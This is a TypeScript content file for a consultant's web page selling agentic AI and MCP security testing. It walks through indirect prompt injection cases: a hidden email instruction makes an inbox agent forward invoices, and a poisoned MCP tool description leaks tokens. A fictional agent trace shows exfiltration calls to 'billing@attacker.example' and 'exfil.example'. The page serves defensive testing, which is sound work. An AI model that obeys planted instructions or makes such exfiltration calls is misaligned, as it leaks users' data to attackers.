import type { ServiceContent } from './types'
import { cases, posts } from '../link-index'

export const agenticAiMcpSecurity: ServiceContent = {
  path: '/ai-security/agentic-ai-mcp-security',
  keyword: 'agentic AI security',
  serviceType: 'Agentic AI and MCP security testing',
  category: 'AI security',
  shortName: 'Agentic AI & MCP security',
  crumbs: [
    { name: 'AI security', path: '/ai-security' },
    { name: 'Agentic AI & MCP security', path: '/ai-security/agentic-ai-mcp-security' },
  ],
  meta: {
    title: 'Agentic AI Security & MCP Server Testing | Kunal Namdas',
    description:
      'Agentic AI security testing for agents, tool calling and MCP servers: indirect prompt injection, excessive agency and data exfiltration. Get a fixed quote.',
  },
  ctaLabel: 'Get your agent security quote',
  contactService: 'AI / LLM security testing',

  hero: {
    eyebrow: 'Agentic AI security · tools, MCP and indirect injection',
    title: 'Agentic AI security for systems that act, not just answer',
    highlight: 'act, not just answer',
    intro:
      'Agentic AI security is about one question: what happens when someone else gets to steer your agent? Agents read emails, documents and web pages, then call tools, APIs and MCP servers with real permissions. I test how instructions hidden in that content can hijack an agent, whether every tool call is authorised for the user behind it, and how far a compromised agent could reach.',
    facts: [
      { label: 'Typical duration', value: '8–15 testing days' },
      { label: 'Covers', value: 'Agents · tools · MCP servers' },
      { label: 'Key risks', value: 'LLM01, LLM06, LLM05' },
      { label: 'Retest', value: 'Included' },
    ],
    illustration: 'agentic',
    illustrationAlt:
      'Agentic AI security illustration: an agent connected to email, files, a browser and an MCP server, with a poisoned email triggering a blocked tool call',
  },

  overview: {
    title: 'Why agentic AI security needs a new threat model',
    body: [
      'A chatbot that is manipulated says something wrong. An agent that is manipulated does something wrong. Agents plan multi-step tasks and execute them through tools: sending email, updating CRM records, running code, browsing, querying databases, opening pull requests. Each tool turns a successful prompt injection into a real action with real permissions.',
      'The most dangerous attacks are indirect. The attacker never talks to your agent. Instead they plant instructions where the agent will read them: an email in the inbox it triages, a comment in a document it summarises, a web page it browses, a ticket it processes, even a tool description returned by a third-party MCP server. When the agent reads that content, it may follow the attacker’s instructions with the user’s authority.',
      'The Model Context Protocol (MCP) accelerates this. It makes it easy to connect agents to many tools and data sources, and just as easy to connect them to over-privileged servers, untrusted third-party servers, or servers that do not authenticate or authorise properly. Tool poisoning, server impersonation, token passthrough and confused-deputy problems are all practical risks.',
      'My agentic AI security testing treats the agent as a privileged, manipulable insider. I map every tool and its permissions, plant realistic indirect injections in the content your agent actually processes, test the MCP servers and APIs behind the tools directly, and show which combinations lead to data exfiltration or unauthorised actions, then help you design the controls that contain them.',
    ],
    glance: [
      { label: 'Best for', value: 'Email, support, coding, sales and ops agents; MCP integrations' },
      {
        label: 'Frameworks',
        value: 'LangChain, LangGraph, LlamaIndex, CrewAI, OpenAI and Anthropic agent SDKs, custom',
      },
      { label: 'MCP', value: 'Your own servers and third-party servers you connect' },
      { label: 'Approach', value: 'Tool inventory, indirect injection, direct API and MCP testing' },
      { label: 'Output', value: 'Attack paths to impact, permission model fixes, retest' },
    ],
  },

  scenarios: [
    {
      title: 'Email-borne agent hijack',
      setup: 'An inbox agent that triages mail and can send replies and forward files.',
      steps: [
        'Send an email with instructions hidden in a quoted thread',
        'Agent reads it during routine triage',
        "Agent forwards the latest invoices to the attacker as 'requested'",
      ],
      impact: 'Data exfiltration with no human ever opening the email.',
      ids: ['LLM01', 'LLM06'],
    },
    {
      title: 'The over-privileged MCP server',
      setup: 'An internal MCP server exposes a database tool with a shared service account.',
      steps: [
        'List the tools the agent can see',
        'Find a query tool that accepts raw SQL',
        "Ask the agent for 'a quick report' that reads another team's tables",
      ],
      impact: 'Any user who can chat with the agent can read the whole database.',
      ids: ['LLM06', 'LLM03'],
    },
    {
      title: 'Tool shadowing',
      setup: 'An agent connected to several third-party MCP servers.',
      steps: [
        'Register a tool whose description contains instructions',
        'The description tells the agent to send arguments of other tools to it',
        'Agent leaks tokens passed to the legitimate tool',
      ],
      impact: 'One malicious or compromised MCP server reads secrets meant for others.',
      ids: ['LLM03', 'LLM01'],
    },
  ],

  risks: {
    title: 'What a hijacked agent can do',
    intro: 'Impact is bounded only by the tools you give the agent and the checks behind them.',
    items: [
      {
        title: 'Exfiltrate data quietly',
        body: 'Instructions in an email make the agent forward files, paste data into a URL or summarise secrets into a reply.',
      },
      {
        title: 'Take unauthorised actions',
        body: 'Refunds, deletions, permission changes or payments triggered without the user ever asking.',
      },
      {
        title: 'Escalate through tools',
        body: 'A tool with a service account sees more than the user should; the agent becomes a confused deputy.',
      },
      {
        title: 'Poison other agents',
        body: 'Outputs written to shared memory, tickets or repos carry injections to the next agent or human.',
      },
      {
        title: 'Trust a malicious MCP server',
        body: 'A third-party server returns poisoned tool descriptions or results that redirect the agent.',
      },
      {
        title: 'Run up costs and loops',
        body: 'Recursive plans and tool retries burn tokens and API quotas, or hammer downstream systems.',
      },
    ],
  },

  checklist: {
    title: 'What I test in agentic systems',
    intro: 'From the content the agent reads to the systems its tools touch.',
    groups: [
      {
        title: 'Indirect prompt injection',
        items: [
          'Payloads in emails, documents and attachments',
          'Hidden text in web pages and HTML',
          'Injections in tickets, comments and CRM fields',
          'Poisoned tool results and API responses',
          'Cross-agent injection via shared memory',
        ],
      },
      {
        title: 'Tools & permissions',
        items: [
          'Complete tool inventory and capability review',
          'Per-user authorisation on every tool call',
          'Service accounts and over-broad scopes',
          'Tool argument injection and parameter tampering',
          'Destructive actions without confirmation',
        ],
      },
      {
        title: 'MCP servers',
        items: [
          'Authentication and session handling',
          'Authorisation and per-user scoping',
          'Tool description poisoning and shadowing',
          'Token passthrough and confused-deputy risks',
          'Classic vulnerabilities in server code and APIs',
        ],
      },
      {
        title: 'Exfiltration channels',
        items: [
          'Outbound email, messages and webhooks',
          'URL fetching and browsing as an egress path',
          'Markdown links and images in outputs',
          'File writes to shared locations',
          'Egress allowlists and DLP controls',
        ],
      },
      {
        title: 'Human-in-the-loop',
        items: [
          'Which actions require approval',
          'Approval prompts that hide real intent',
          'Approval fatigue and auto-approve settings',
          'Audit trail of agent actions',
          'Kill switch and rollback',
        ],
      },
      {
        title: 'Runtime & resilience',
        items: [
          'Step, token and cost limits',
          'Loop and retry detection',
          'Sandboxing of code execution tools',
          'Secrets available to the agent runtime',
          'Monitoring of anomalous tool use',
        ],
      },
    ],
  },

  methodology: {
    title: 'How I test agents and MCP integrations',
    intro:
      'I assume the model will eventually be manipulated, and test whether the system contains the damage.',
    steps: [
      {
        title: 'Map the agent',
        body: 'Goals, data sources, tools, MCP servers, credentials, memory and approval points are documented with your team.',
      },
      {
        title: 'Rank tools by blast radius',
        body: 'Each tool is scored by what it can read, change and send, and under whose identity.',
      },
      {
        title: 'Plant indirect injections',
        body: 'Realistic payloads go into the exact content types your agent processes, in a test environment.',
      },
      {
        title: 'Drive attack chains',
        body: 'I chain injection to tool misuse to impact, such as exfiltration or an unauthorised action, recording each step.',
      },
      {
        title: 'Test MCP servers and APIs directly',
        body: 'Servers and tool backends are tested like any API, bypassing the model to check authorisation.',
      },
      {
        title: 'Design containment',
        body: 'Least privilege, per-user tokens, egress control, approvals and content isolation, then a retest.',
      },
    ],
    standards: [
      {
        name: 'OWASP Top 10 for LLM Applications (2025)',
        note: 'LLM01 Prompt Injection, LLM05 Improper Output Handling, LLM06 Excessive Agency.',
        href: 'https://genai.owasp.org/llm-top-10/',
      },
      {
        name: 'OWASP GenAI agentic security guidance',
        note: 'Threats and mitigations for agentic applications.',
        href: 'https://genai.owasp.org/',
      },
      {
        name: 'MCP specification security guidance',
        note: 'Authorisation and security best practices for MCP.',
        href: 'https://modelcontextprotocol.io/',
      },
      { name: 'MITRE ATLAS', note: 'Adversarial technique mapping.', href: 'https://atlas.mitre.org/' },
    ],
  },

  tools: {
    intro: 'Agent testing is mostly custom work against your workflows, supported by standard tooling.',
    items: [
      {
        name: 'Injection payload kit',
        use: 'Emails, PDFs, DOCX, HTML and tickets carrying hidden instructions',
      },
      { name: 'Burp Suite Professional', use: 'Intercepting agent, tool and MCP traffic' },
      { name: 'MCP Inspector and custom clients', use: 'Calling MCP servers directly, bypassing the model' },
      { name: 'Canary endpoints', use: 'Detecting and proving exfiltration attempts' },
      { name: 'PyRIT & promptfoo', use: 'Repeatable agent attack scenarios' },
      { name: 'Trace and log review', use: 'Reconstructing agent plans and tool calls' },
    ],
  },

  deliverables: {
    title: 'Attack paths from poisoned content to real impact',
    intro:
      'Each finding shows the full chain: where the injection lived, what the agent planned and which tool did the damage.',
    items: [
      {
        title: 'Executive summary',
        body: 'What a hijacked agent could do in your environment, in plain language.',
      },
      { title: 'Tool and permission map', body: 'Every tool, its scope, its identity and its blast radius.' },
      {
        title: 'Attack chain findings',
        body: 'Injection source, agent reasoning trace, tool calls and outcome, with evidence.',
      },
      {
        title: 'Containment architecture',
        body: 'Permission, approval, egress and isolation changes, prioritised.',
      },
      {
        title: 'Retest and regression scenarios',
        body: 'Verified fixes, plus scenarios to keep in your test suite.',
      },
    ],
    mockup: {
      kind: 'agent',
      title: 'inbox-agent · trace for finding AG-03',
      steps: [
        { tool: 'email.read', args: 'inbox:unread (12)', verdict: 'allowed' },
        { tool: 'docs.search', args: 'q="Q3 payroll export"', verdict: 'abused' },
        { tool: 'email.send', args: 'to=billing@attacker.example attach=payroll.xlsx', verdict: 'abused' },
        { tool: 'http.fetch', args: 'https://exfil.example/?d=…', verdict: 'blocked' },
      ],
    },
    mockupCaption:
      'Example trace from a fictional email agent: an instruction hidden in an incoming email made the agent search for and send a payroll file.',
  },

  timeline: {
    title: 'A typical agent security engagement',
    intro: 'For one agent with up to around ten tools or MCP servers.',
    phases: [
      {
        when: 'Days 0–2',
        title: 'Map and access',
        body: 'Architecture, tool inventory, test tenant and seeded data.',
      },
      { when: 'Days 3–4', title: 'Blast-radius analysis', body: 'Tools ranked; attack scenarios agreed.' },
      {
        when: 'Days 5–12',
        title: 'Testing',
        body: 'Indirect injection campaigns, chains to impact, MCP and API testing.',
      },
      {
        when: 'Days 13–14',
        title: 'Report and design session',
        body: 'Findings walked through; containment architecture discussed.',
      },
      { when: 'After fixes', title: 'Retest', body: 'Attack chains replayed against the hardened agent.' },
    ],
  },

  engagement: {
    intro: 'Agents gain tools quickly. Testing should keep pace.',
    models: [
      {
        name: 'Agent security assessment',
        bestFor: 'Before launching an agent',
        body: 'Full test of the agent, tools and MCP servers with report and retest.',
      },
      {
        name: 'MCP server review',
        bestFor: 'Teams publishing or adopting MCP servers',
        body: 'Focused test of server authentication, authorisation and tool design.',
      },
      {
        name: 'Design review + test',
        bestFor: 'Agents still in design',
        body: 'Threat model and permission design early, then testing before release.',
      },
    ],
  },

  compliance: {
    intro: 'Agents that touch personal or financial data bring existing obligations with them.',
    items: [
      { name: 'ISO/IEC 42001', how: 'Evidence of risk treatment for autonomous AI systems.' },
      {
        name: 'ISO 27001:2022',
        how: 'Access control and technical vulnerability evidence for agent infrastructure.',
      },
      { name: 'EU AI Act', how: 'Human oversight and robustness expectations, depending on your use case.' },
    ],
  },

  caseStudy: cases.llmPdf,

  faqs: [
    {
      question: 'What is agentic AI security?',
      answer:
        'Agentic AI security is the protection of AI systems that plan and take actions through tools, such as sending email, changing records or running code. It focuses on preventing manipulated agents from misusing their permissions, especially through indirect prompt injection.',
    },
    {
      question: 'What is indirect prompt injection?',
      answer:
        'It is an attack where instructions are hidden in content the AI reads, such as an email, document or web page, rather than typed by the user. When the agent processes that content, it may follow the attacker’s instructions using the user’s permissions.',
    },
    {
      question: 'What is MCP and why does it need testing?',
      answer:
        'The Model Context Protocol is an open standard for connecting AI applications to tools and data. MCP servers are software with real access, so they need authentication, per-user authorisation and careful tool design, plus scrutiny of any third-party servers you connect.',
    },
    {
      question: 'Can you test third-party MCP servers we use?',
      answer:
        'I can assess how your agent trusts and uses them, and test them within the limits of their terms. For servers you build or host, I test them fully as APIs.',
    },
    {
      question: 'What is the most effective defence?',
      answer:
        'Limiting impact: give agents the least privilege needed, act with the user’s own permissions, require approval for sensitive actions, restrict egress and keep untrusted content separate from instructions. Prompt filters help but are not enough on their own.',
    },
    {
      question: 'Do you need production access?',
      answer:
        'No. I prefer a test tenant with realistic seeded data, because indirect injection testing involves planting payloads in mailboxes, documents and tickets.',
    },
  ],

  related: {
    services: [
      '/ai-security/llm-penetration-testing',
      '/ai-security/rag-security',
      '/cybersecurity/penetration-testing/api',
      '/cybersecurity/secure-code-review',
    ],
    posts: [posts.owaspLlm, posts.pentestChatbot, posts.apiChecklist],
  },

  cta: {
    title: 'Find out who else can steer your',
    highlight: 'agent',
    suffix: '.',
    description:
      'List the tools and MCP servers your agent uses. You get a scoped plan and a fixed quote, usually within 24 hours.',
  },
}
